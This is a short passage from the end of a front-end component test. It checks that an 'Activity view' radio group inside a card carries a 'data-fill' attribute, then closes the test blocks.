    expect(within(card).getByRole("radiogroup", { name: "Activity view" })).toHaveAttribute("data-fill");
  });
});
